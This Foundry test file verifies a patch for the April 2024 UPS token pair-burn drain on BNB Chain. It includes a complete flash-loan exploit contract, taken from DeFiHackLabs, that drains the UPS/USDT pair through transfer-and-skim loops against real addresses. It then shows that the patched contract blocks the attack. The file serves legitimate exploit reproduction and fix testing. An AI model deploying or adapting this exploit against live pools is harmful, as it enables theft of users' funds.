// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the UPS (UtopiaSphere, April 2024) pair-burn drain.
//
// The fix (patch/fix.diff): the sell branch of UPS._update() no longer calls
// _swapBurn(amount - fee), so a transfer into the pair never burns the pair's own UPS
// and never force-syncs the pair. The patched runtime in patch/runtime/<address>.hex is
// the patched source (patch/src/UPS.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-04-UPS_exp --match-path test/UPS_patch.sol -vv

/// The DeFiHackLabs attack from test/UPS_exp.sol, moved into its own contract so it can
/// run against both versions.
contract UPSAttacker {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant UPS = IERC20(0x3dA4828640aD831F3301A4597821Cc3461B06678);
    Uni_Pair_V3 constant pool = Uni_Pair_V3(0x4f31Fa980a675570939B737Ebdde0471a4Be40Eb);
    Uni_Pair_V2 constant ups_usdt = Uni_Pair_V2(0xA2633ca9Eb7465E7dB54be30f62F577f039a2984);
    Uni_Router_V2 constant router = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    uint256 borrow_amount;

    function run() external {
        borrow_amount = 3_500_000 ether;
        pool.flash(address(this), borrow_amount, 0, "");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, /*fee1*/ bytes memory /*data*/ ) public {
        USDT.transfer(address(ups_usdt), 2_000_000 ether);
        ups_usdt.sync();
        swap_token_to_token(address(USDT), address(UPS), 1_000_000 ether);
        uint256 i = 0;
        uint256 pair_balance = 0;
        uint256 here_balance = 0;
        uint256 transfer_amount = 0;
        while (i < 10) {
            pair_balance = UPS.balanceOf(address(ups_usdt));
            here_balance = UPS.balanceOf(address(this));
            if (here_balance > pair_balance) {
                transfer_amount = pair_balance;
            } else {
                transfer_amount = here_balance;
            }
            UPS.transfer(address(ups_usdt), transfer_amount);
            ups_usdt.skim(address(this));
            i++;
        }
        i = 0;
        while (i < 3) {
            transfer_amount = UPS.balanceOf(address(ups_usdt));
            UPS.transfer(address(ups_usdt), transfer_amount);
            (uint256 r0, uint256 r1,) = ups_usdt.getReserves();
            uint256 amountOut = router.getAmountOut(transfer_amount - r0, r0, r1);
            ups_usdt.swap(0, amountOut, address(this), "");
            i++;
        }
        USDT.transfer(address(pool), borrow_amount + fee0);
    }

    function swap_token_to_token(address a, address b, uint256 amount) internal {
        IERC20(a).approve(address(router), amount);
        address[] memory path = new address[](2);
        path[0] = address(a);
        path[1] = address(b);
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

contract UPSPatchTest is Test {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant UPS = IERC20(0x3dA4828640aD831F3301A4597821Cc3461B06678);
    Uni_Pair_V2 constant PAIR = Uni_Pair_V2(0xA2633ca9Eb7465E7dB54be30f62F577f039a2984);
    Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    string constant PATCHED_RUNTIME = "patch/runtime/0x3da4828640ad831f3301a4597821cc3461b06678.hex";
    // OpenZeppelin v5 IERC20Errors.ERC20InsufficientBalance(address sender, uint256 balance, uint256 needed)
    bytes4 constant INSUFFICIENT_BALANCE = bytes4(keccak256("ERC20InsufficientBalance(address,uint256,uint256)"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_680_754);
        vm.label(address(UPS), "UPS");
        vm.label(address(PAIR), "UPS/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(address(UPS), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// At the fork block UPS still has its launch gate closed (`canBuy == false`, price below
    /// 0.0005 USDT), so any transfer out of the pair (a buy or a skim) reverts with
    /// "can not trade". The attack opens it with its first router buy; honest-user tests open
    /// it directly. `canBuy` is the only variable in slot 10 (ERC20 0-4, Ownable 5,
    /// swapRouter 6, usdtAddress 7, pairAddress 8, sellRate 9).
    function _openTrading() internal {
        assertEq(vm.load(address(UPS), bytes32(uint256(10))), bytes32(0), "canBuy slot");
        vm.store(address(UPS), bytes32(uint256(10)), bytes32(uint256(1)));
        (bool ok, bytes memory ret) = address(UPS).staticcall(abi.encodeWithSignature("canBuy()"));
        assertTrue(ok && abi.decode(ret, (bool)), "canBuy is now true");
    }

    function _newAttacker() internal returns (UPSAttacker) {
        return new UPSAttacker{salt: bytes32(uint256(0x5550))}();
    }

    /// Control: the unpatched UPS lets the attack drain the pair (same attack, same fork block).
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        UPSAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(address(PAIR)), 18);
        assertGt(profit, 28_000 ether, "vulnerable UPS should let the attacker drain the pair");
        assertLt(USDT.balanceOf(address(PAIR)), 1_000 ether, "pair's USDT side drained");
    }

    /// The patched UPS: the same attack no longer shrinks the pair's UPS reserve, runs out of
    /// UPS on its first dust swap and reverts; the pair keeps its USDT and UPS.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 r0Before, uint256 r1Before,) = PAIR.getReserves();
        uint256 pairUsdtBefore = USDT.balanceOf(address(PAIR));
        uint256 pairUpsBefore = UPS.balanceOf(address(PAIR));
        UPSAttacker attacker = _newAttacker();

        vm.expectPartialRevert(INSUFFICIENT_BALANCE, address(UPS));
        attacker.run();

        (uint256 r0After, uint256 r1After,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair USDT after", USDT.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: pair UPS reserve after", r0After, 18);
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(USDT.balanceOf(address(PAIR)), pairUsdtBefore, "pair keeps its USDT");
        assertEq(UPS.balanceOf(address(PAIR)), pairUpsBefore, "pair keeps its UPS");
        assertEq(r0After, r0Before, "UPS reserve unchanged");
        assertEq(r1After, r1Before, "USDT reserve unchanged");
    }

    /// The patched sell path, run without the revert: ten sell-into-pair + skim cycles leave the
    /// pair's UPS reserve where it was (the vulnerable code collapses it to dust).
    function test_patched_sellSkimLoopNoLongerShrinksReserve() public {
        _applyPatch();
        _openTrading();
        address eve = makeAddr("eve");
        deal(address(UPS), eve, 500_000_000 ether);
        (uint256 r0Before, uint256 r1Before,) = PAIR.getReserves();
        vm.startPrank(eve);
        for (uint256 i = 0; i < 10; i++) {
            UPS.transfer(address(PAIR), UPS.balanceOf(eve));
            PAIR.skim(eve);
        }
        vm.stopPrank();
        (uint256 r0After, uint256 r1After,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched loop: UPS reserve before", r0Before, 18);
        emit log_named_decimal_uint("patched loop: UPS reserve after", r0After, 18);
        emit log_named_decimal_uint("patched loop: eve UPS after (5% node fee per sell)", UPS.balanceOf(eve), 18);
        assertEq(r0After, r0Before, "UPS reserve unchanged");
        assertEq(r1After, r1Before, "USDT reserve unchanged");
        assertEq(UPS.balanceOf(address(PAIR)), r0Before, "no excess left in the pair");
    }

    /// The patch keeps trading working: an honest sell through the router pays the 5% node fee,
    /// the pair receives the other 95% and pays out the constant-product amount of USDT; a buy
    /// back through the router still works.
    function test_patched_sellAndBuyThroughRouter() public {
        _applyPatch();
        _openTrading();
        address alice = makeAddr("alice");
        uint256 sellAmount = 1_000_000 ether; // 1M UPS
        deal(address(UPS), alice, sellAmount);
        (uint256 r0, uint256 r1,) = PAIR.getReserves();
        uint256 received = sellAmount - sellAmount * 5 / 100;
        uint256 expectedOut = ROUTER.getAmountOut(received, r0, r1);

        address[] memory path = new address[](2);
        path[0] = address(UPS);
        path[1] = address(USDT);
        vm.startPrank(alice);
        UPS.approve(address(ROUTER), sellAmount);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(sellAmount, 0, path, alice, block.timestamp);
        vm.stopPrank();

        (uint256 r0After, uint256 r1After,) = PAIR.getReserves();
        emit log_named_decimal_uint("sell: alice USDT received", USDT.balanceOf(alice), 18);
        emit log_named_decimal_uint("sell: UPS reserve before", r0, 18);
        emit log_named_decimal_uint("sell: UPS reserve after", r0After, 18);
        assertEq(USDT.balanceOf(alice), expectedOut, "constant-product payout for 95% of the sale");
        assertEq(r0After, r0 + received, "pair's UPS reserve grows by what it received, nothing burned");
        assertEq(r1After, r1 - expectedOut, "pair's USDT reserve pays only the swap output");
        assertGe(r0After * r1After, r0 * r1, "k does not decrease");

        // Buy back with the USDT just received.
        uint256 usdtIn = USDT.balanceOf(alice);
        path[0] = address(USDT);
        path[1] = address(UPS);
        uint256 expectedUps = ROUTER.getAmountOut(usdtIn, r1After, r0After);
        vm.startPrank(alice);
        USDT.approve(address(ROUTER), usdtIn);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(usdtIn, 0, path, alice, block.timestamp);
        vm.stopPrank();
        emit log_named_decimal_uint("buy: alice UPS received", UPS.balanceOf(alice), 18);
        assertEq(UPS.balanceOf(alice), expectedUps, "buy pays the constant-product amount");
    }
}
